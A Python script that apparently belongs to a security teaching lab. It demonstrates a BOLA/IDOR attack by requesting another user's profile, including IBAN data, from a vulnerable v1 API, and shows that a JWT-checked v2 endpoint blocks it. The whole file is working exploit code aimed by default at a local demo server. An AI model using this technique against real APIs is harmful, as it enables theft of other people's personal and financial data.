#!/usr/bin/env python3
"""
BOLA (IDOR) Attack Script
Attempts to steal another user's data by manipulating the user_id parameter.
"""
import argparse
import json
import requests
import sys

def run_bola_attack(target_url: str, attacker_token: str, target_user_id: int = 2):
    """
    Execute BOLA attack: Try to access target user's profile.
    
    Args:
        target_url: API base URL
        attacker_token: Attacker's JWT token
        target_user_id: ID of the user to target (default: 2)
    """
    try:
        # Remplacer localhost par 127.0.0.1 pour éviter les problèmes de résolution DNS
        target_url = target_url.replace('localhost', '127.0.0.1')
        
        # Determine API version from URL BEFORE modifying it
        api_version = "v1" if "/v1" in target_url else "v2"
        
        # Build the URL correctly
        if api_version == "v1":
            # V1: Direct access with user_id in URL
            # If target_url is "http://127.0.0.1:8000/v1", keep it as is
            if target_url.endswith("/v1"):
                url = f"{target_url}/profile/{target_user_id}"
            else:
                url = f"{target_url}/v1/profile/{target_user_id}"
            headers = {}
        else:
            # V2: Try to access profile endpoint (should fail - JWT extracts ID)
            if target_url.endswith("/v2"):
                url = f"{target_url}/profile"
            else:
                url = f"{target_url}/v2/profile"
            headers = {"Authorization": f"Bearer {attacker_token}"}
        
        response = requests.get(url, headers=headers, timeout=60)
        
        # Check if attack succeeded
        if response.status_code == 200:
            data = response.json()
            
            # Check if we got Rachidatou's data
            if api_version == "v1":
                # In V1, check for sensitive PII
                if "IBAN" in str(data) or "Sicap" in str(data) or data.get("username") == "rachidatou":
                    return {
                        "success": True,
                        "message": "🚨 BOLA ATTACK SUCCESSFUL! Stolen sensitive data.",
                        "details": {
                            "victim": "Rachidatou (ID: 2)",
                            "stolen_data": data,
                            "severity": "CRITICAL",
                            "vulnerability": "BOLA/IDOR - No ownership verification"
                        }
                    }
            else:
                # In V2, we should only see our own data
                if data.get("username") == "rachidatou":
                    return {
                        "success": True,
                        "message": "BOLA attack succeeded (unexpected in V2)",
                        "details": data
                    }
                else:
                    return {
                        "success": False,
                        "message": "✅ BOLA ATTACK BLOCKED! V2 correctly returned only attacker's data.",
                        "details": {
                            "returned_user": data.get("username"),
                            "expected_victim": "rachidatou",
                            "protection": "JWT-based ownership verification"
                        }
                    }
        
        return {
            "success": False,
            "message": f"Attack failed with status {response.status_code}",
            "details": {"status_code": response.status_code, "response": response.text}
        }
    
    except requests.exceptions.RequestException as e:
        return {
            "success": False,
            "message": f"Network error: {str(e)}",
            "details": {"error": str(e)}
        }
    except Exception as e:
        return {
            "success": False,
            "message": f"Attack execution failed: {str(e)}",
            "details": {"error": str(e)}
        }

def main():
    parser = argparse.ArgumentParser(description="BOLA/IDOR Attack Simulation")
    parser.add_argument("--target", required=True, help="Target API URL (e.g., http://localhost:8000/v1)")
    parser.add_argument("--token", required=True, help="Attacker's authentication token")
    parser.add_argument("--victim-id", type=int, default=2, help="Target user ID to attack (default: 2)")
    
    args = parser.parse_args()
    
    result = run_bola_attack(args.target, args.token, args.victim_id)
    print(json.dumps(result, indent=2))
    
    sys.exit(0 if result["success"] else 1)

if __name__ == "__main__":
    main()
